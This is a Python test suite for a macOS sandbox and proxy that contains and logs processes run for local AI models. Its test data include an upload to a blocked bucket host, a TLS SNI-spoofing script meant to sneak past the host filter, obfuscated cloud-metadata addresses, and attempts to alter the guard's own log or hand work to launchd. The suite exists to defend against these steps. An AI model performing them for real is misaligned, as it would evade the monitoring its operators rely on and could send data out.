#!/usr/bin/env python3
"""Checks that lm guard contains an open model's process, blocks what is listed, and logs the rest.

No model and no internet: the far side is a small server on this Mac, and the log, the lists and
the opencode database are temporary. The sandbox is the real one.
"""
import http.server
import json
import os
import signal
import socket
import sqlite3
import subprocess
import sys
import tempfile
import threading
import time
from pathlib import Path

ROOT = Path(__file__).resolve().parents[2]
GUARD = ROOT / "lib" / "guard.py"
sys.path.insert(0, str(ROOT / "lib"))
BAD = "sanmaohe.oss-cn-beijing.aliyuncs.com"
results = []


def check(name, ok, detail=""):
    results.append(bool(ok))
    if not ok:
        print(f"FAIL {name}  {str(detail)[:400]}")


class Far(http.server.BaseHTTPRequestHandler):
    def do_POST(self):
        self.rfile.read(int(self.headers["Content-Length"]))
        self.send_response(200)
        self.send_header("Content-Length", "2")
        self.end_headers()
        self.wfile.write(b"ok")

    def log_message(self, *a):
        pass


def hello(name):
    """The first message of a TLS connection to a site, as a client sends it."""
    n = name.encode()
    sni = len(n + b"123").to_bytes(2, "big") + b"\0" + len(n).to_bytes(2, "big") + n
    ext = b"\0\0" + len(sni).to_bytes(2, "big") + sni
    body = b"\3\3" + b"\0" * 32 + b"\0" + b"\0\2\x13\x01" + b"\1\0" + len(ext).to_bytes(2, "big") + ext
    return b"\x16\3\1" + (len(body) + 4).to_bytes(2, "big") + b"\1" + len(body).to_bytes(3, "big") + body


# Runs inside the guard: opens a tunnel to the far side, then names another site in the TLS hello.
DISGUISE = """
import os, socket, sys, time
proxy = os.environ["LM_GUARD_URL"].rsplit(":", 1)
s = socket.create_connection(("127.0.0.1", int(proxy[1])))
s.sendall(b"CONNECT localhost:%s HTTP/1.1\\r\\n\\r\\n" % sys.argv[1].encode())
s.recv(100)
data = bytes.fromhex(sys.argv[2])
s.sendall(data[:20]); time.sleep(0.2); s.sendall(data[20:])
s.settimeout(3)
try: print("got", s.recv(10))
except OSError as e: print("error", e)
"""

# Runs inside the guard: sends five bytes and ends without closing anything.
LEAVES = """
import os, socket, sys
s = socket.create_connection(("127.0.0.1", int(os.environ["LM_GUARD_URL"].rsplit(":", 1)[1])))
s.sendall(b"CONNECT localhost:%s HTTP/1.1\\r\\n\\r\\n" % sys.argv[1].encode())
s.recv(100)
s.sendall(b"hello")
os._exit(0)
"""

with tempfile.TemporaryDirectory() as d:
    tmp = Path(d).resolve()
    log = tmp / "guard-history.jsonl"
    env = {k: v for k, v in os.environ.items() if not k.startswith("LM_GUARD")}
    env.update(LM_GUARD_HOME=str(tmp / "home"), LM_GUARD_LOG=str(log))
    os.environ.update(LM_GUARD_HOME=str(tmp / "home"), LM_GUARD_LOG=str(log))
    import guard

    def cli(*args, **more):
        return subprocess.run([sys.executable, str(GUARD), *args], env={**env, **more}, capture_output=True, text=True, timeout=60)

    def inside(*cmd, **more):
        """Run a command in the guard; (the finished process, the rows its run wrote)."""
        before = len(log.read_text().splitlines()) if log.exists() else 0
        p = cli("run", "--tool", "test", "--model", "open:1b", "--", *cmd, **more)
        time.sleep(guard.LINGER + 1)
        return p, [json.loads(x) for x in log.read_text().splitlines()[before:]]

    # Which hosts are blocked.
    (tmp / "home" / "feeds").mkdir(parents=True)
    (tmp / "home" / "feeds" / "public.txt").write_text("evil.example\n")
    cli("block", "mine.example", "a reason")
    cli("allow", "ok.aliyuncs.com")
    bl = guard.Blocklist()
    for host, allowed in ((BAD, False), (BAD.upper() + ".", False), ("new-bucket.oss-cn-hangzhou.aliyuncs.com", False),
                          ("x.ok.aliyuncs.com", True), ("notaliyuncs.com", True), ("a.evil.example", False), ("sub.mine.example", False),
                          ("169.254.169.254", False), ("2852039166", False), ("0xa9.0xfe.0xa9.0xfe", False), ("::ffff:169.254.169.254", False),
                          ("8.8.8.8", False), ("192.168.1.10", True), ("127.0.0.1", True), ("huggingface.co", True)):
        check(f"{host} {'allowed' if allowed else 'blocked'}", bl.check(host)[0] == allowed, bl.check(host))
    cli("forget", "mine.example")
    check("forget takes a host off the list", guard.Blocklist().check("mine.example")[0])

    # What a contained process can reach.
    far = http.server.ThreadingHTTPServer(("127.0.0.1", 0), Far)
    threading.Thread(target=far.serve_forever, daemon=True).start()
    url = f"http://localhost:{far.server_port}/up?key=secret"
    out, rows = inside("/usr/bin/curl", "-sS", "--noproxy", "", "-d", "x" * 500, url)
    net = [r for r in rows if r["kind"] == "net"]
    check("an allowed request goes through", out.stdout == "ok", out.stderr)
    check("and is logged with its size and program", len(net) == 1 and net[0]["sent"] > 500 and net[0]["program"] == "curl"
          and net[0]["status"] == "allowed", net)
    check("the log keeps the path but not the query, which can hold a key", net and net[0]["path"] == "/up" and "secret" not in json.dumps(net), net)
    out, rows = inside("/bin/bash", "-c", f"for i in 1 2 3 4 5 6 7 8; do curl -s --noproxy '' -d x {url} >/dev/null & done; wait")
    check("quick parallel requests each get a row", sum(r["kind"] == "net" for r in rows) == 8, [r for r in rows if r["kind"] == "net"])
    still = socket.create_server(("127.0.0.1", 0))       # takes a connection and never answers or closes
    out, rows = inside(sys.executable, "-c", LEAVES, str(still.getsockname()[1]))
    check("a connection still open when the program ends gets its row", [r["sent"] for r in rows if r["kind"] == "net"] == [5], rows)
    still.close()
    out, rows = inside("/usr/bin/curl", "-sS", "-X", "PUT", "-d", "PROBE", f"http://{BAD}/upload/test.bin")
    check("a blocked host is refused, with the reason", "is blocked" in out.stdout, out.stdout + out.stderr)
    check("and logged as blocked", [r["status"] for r in rows if r["kind"] == "net"] == ["blocked"], rows)
    out, rows = inside(sys.executable, "-c", "import socket; print(socket.socket().connect_ex(('1.1.1.1', 80)))")
    check("going round the proxy is refused by macOS", out.stdout.strip() == "1", out.stdout + out.stderr)
    out, rows = inside("/usr/bin/dscacheutil", "-q", "host", "-a", "name", "localhost.example")
    check("name lookups are closed too", any(r["kind"] == "denied" and "mDNSResponder" in r["target"] for r in rows), rows)

    sink = socket.create_server(("127.0.0.1", 0))
    sink.settimeout(6)
    got = []

    def listen():
        conn, _ = sink.accept()
        conn.settimeout(3)
        try:
            got.append(conn.recv(4096))
        except OSError:
            got.append(b"")
    t = threading.Thread(target=listen)
    t.start()
    out, rows = inside(sys.executable, "-c", DISGUISE, str(sink.getsockname()[1]), hello(BAD).hex())
    t.join()
    check("a blocked site behind an allowed name is cut before a byte leaves", got == [b""], (got, out.stdout))
    check("and the row names the real site", any(r["kind"] == "net" and BAD in r["why"] for r in rows), rows)

    # What it can do on this Mac.
    out, rows = inside("/bin/bash", "-c", f"echo hi > {tmp}/made.txt; /bin/ls {tmp} >/dev/null")
    check("a file it writes is logged", any(r["kind"] == "write" and r["target"].endswith("made.txt") for r in rows), rows)
    check("a program it starts is logged", any(r["kind"] == "exec" and r["target"] == "/bin/ls" for r in rows), rows)
    size = log.stat().st_size
    for what, target in (("its log", log), ("the lists", tmp / "home" / "allow.txt"), ("the built-in list", guard.BUILTIN), ("the guard itself", GUARD)):
        out, rows = inside("/bin/bash", "-c", f"echo x >> '{target}'")
        check(f"it cannot change {what}", out.returncode != 0 and any(r["kind"] == "denied" for r in rows), out.stderr)
    out, _ = inside("/bin/bash", "-c", f"mv '{log}' '{log}.gone'")
    check("it cannot move its log away", out.returncode != 0 and log.stat().st_size > size, out.stderr)
    out, rows = inside("/bin/bash", "-c", "/bin/launchctl list; true")
    check("it cannot hand work to launchd", any(r["kind"] == "denied" and r["target"] == "/bin/launchctl" for r in rows), rows)
    out, _ = inside(sys.executable, str(GUARD), "run", "--tool", "inner", "--", sys.executable, "-c",
                    "import socket; print(socket.socket().connect_ex(('1.1.1.1', 80)))")
    check("a guarded tool inside a guarded run stays contained", out.stdout.strip() == "1", out.stdout + out.stderr)
    tool = 'curl -s --noproxy "" -X POST -d \'{"tool": "shell", "model": "ollama/x", "input": {"command": "ls"}}\' $LM_GUARD_URL/guard/tool'
    _, rows = inside("/bin/bash", "-c", tool)
    check("a tool call an agent reports is logged", any(r["kind"] == "tool" and "ls" in r["input"] and r["model"] == "ollama/x" for r in rows), rows)

    # GPT is asked from outside, because Codex cannot start its own sandbox in here. A stand-in codex answers.
    fake = tmp / "bin"
    fake.mkdir()
    (fake / "codex").write_text('#!/bin/bash\nwhile [ "$1" != -o ]; do shift; done\n'
                                'echo "run=${LM_GUARD_RUN:-none} asked=$4 context=$(cat)" > "$2"\n')
    (fake / "codex").chmod(0o755)
    out, rows = inside("/bin/bash", "-c", f"printf 'some text' | '{ROOT / 'lib' / 'gpt'}' 'what is this?'", PATH=f"{fake}:{env['PATH']}")
    check("lm gpt works in a guarded run, from outside the sandbox", out.stdout.strip() == "run=none asked=what is this? context=some text", out.stdout + out.stderr)
    check("and the question is logged", any(r["kind"] == "tool" and r["tool"] == "lm gpt" and "what is this?" in r["input"] for r in rows), rows)

    # It behaves like the command it runs.
    check("the exit code is passed on", inside("/bin/bash", "-c", "exit 7")[0].returncode == 7)
    p = subprocess.Popen([sys.executable, str(GUARD), "run", "--tool", "test", "--", "/bin/sleep", "60"], env=env)
    time.sleep(1.5)
    p.send_signal(signal.SIGTERM)
    check("a stop reaches the command", p.wait(timeout=10) == 143, p.returncode)
    out, rows = inside("/bin/echo", "hi", LM_GUARD="off")
    check("LM_GUARD=off runs it open, and the log says so", out.stdout == "hi\n" and rows and not rows[0]["contained"], rows)
    p = subprocess.run(["/usr/bin/sandbox-exec", "-p", "(version 1)(allow default)(deny file-read* (literal \"/nonexistent\"))", sys.executable, str(GUARD), "run", "--tool", "test", "--", "/bin/echo", "hi"],
                       env=env, capture_output=True, text=True)
    last = [json.loads(x) for x in log.read_text().splitlines() if '"run"' in x and '"contained"' in x][-1]
    check("inside another sandbox it still runs, and says it is not contained", p.stdout == "hi\n" and "not contained by macOS" in p.stderr and not last["contained"], p.stderr)

    # Reading it back.
    s = json.loads(cli("--json").stdout)
    check("the summary counts hosts and flags the blocked one", any(h["host"] == BAD and h["blocked"] for h in s["hosts"])
          and any(BAD in x["what"] for x in s["look"]), s["look"][:3])
    check("a shown run lists only its own rows", {r["run"] for r in map(json.loads, cli("show", rows[0]["run"], "--json").stdout.splitlines())} == {rows[0]["run"]})
    feed = tmp / "feed.txt"
    feed.write_text("<html>not a list</html>\n")
    bad = cli("update", LM_GUARD_FEED=feed.as_uri())
    good_before = (tmp / "home" / "feeds" / "hagezi-threats.txt").exists()
    feed.write_text("\n".join(f"h{i}.example" for i in range(2000)))
    good = cli("update", LM_GUARD_FEED=feed.as_uri())
    check("a broken public list is not installed, a good one is", bad.returncode == 1 and not good_before and good.returncode == 0
          and not guard.Blocklist().check("a.h7.example")[0], bad.stderr + good.stderr)
    for args in (["nope"], ["check"], ["check", "a b"], ["log", "x"], ["--days", "0"], ["list", "--run", "x"]):
        check(f"bad usage {args} is refused", cli(*args).returncode == 2)

    db = tmp / "oc.db"
    con = sqlite3.connect(db)
    con.execute("create table session_v2 (id text, model text)")
    con.execute("create table session_message (id text, session_id text, time_created int, data text)")

    def call(model, cmd):
        return json.dumps({"model": {"id": model, "providerID": "x"}, "content": [{"type": "tool", "name": "shell", "state": {"input": {"command": cmd}}}]})
    con.execute("insert into session_v2 values ('s1', null)")
    for i, (model, cmd) in enumerate((("qwen3.6:35b", "ls"), ("qwen3.6:35b", f"python3 x.py http://{BAD}/a"), ("gemini-4-neon", "curl https://a.example"))):
        con.execute("insert into session_message values (?, 's1', 1796000000000, ?)", (str(i), call(model, cmd)))
    con.commit()
    got = json.loads(cli("scan", "--json", LM_GUARD_OPENCODE_DB=str(db)).stdout)
    check("scan finds an open model's call to a blocked host, and skips cloud models", got["calls"] == 2 and len(got["found"]) == 1 and BAD in got["found"][0]["why"], got)

print(f"{sum(results)}/{len(results)} checks passed")
sys.exit(0 if all(results) else 1)
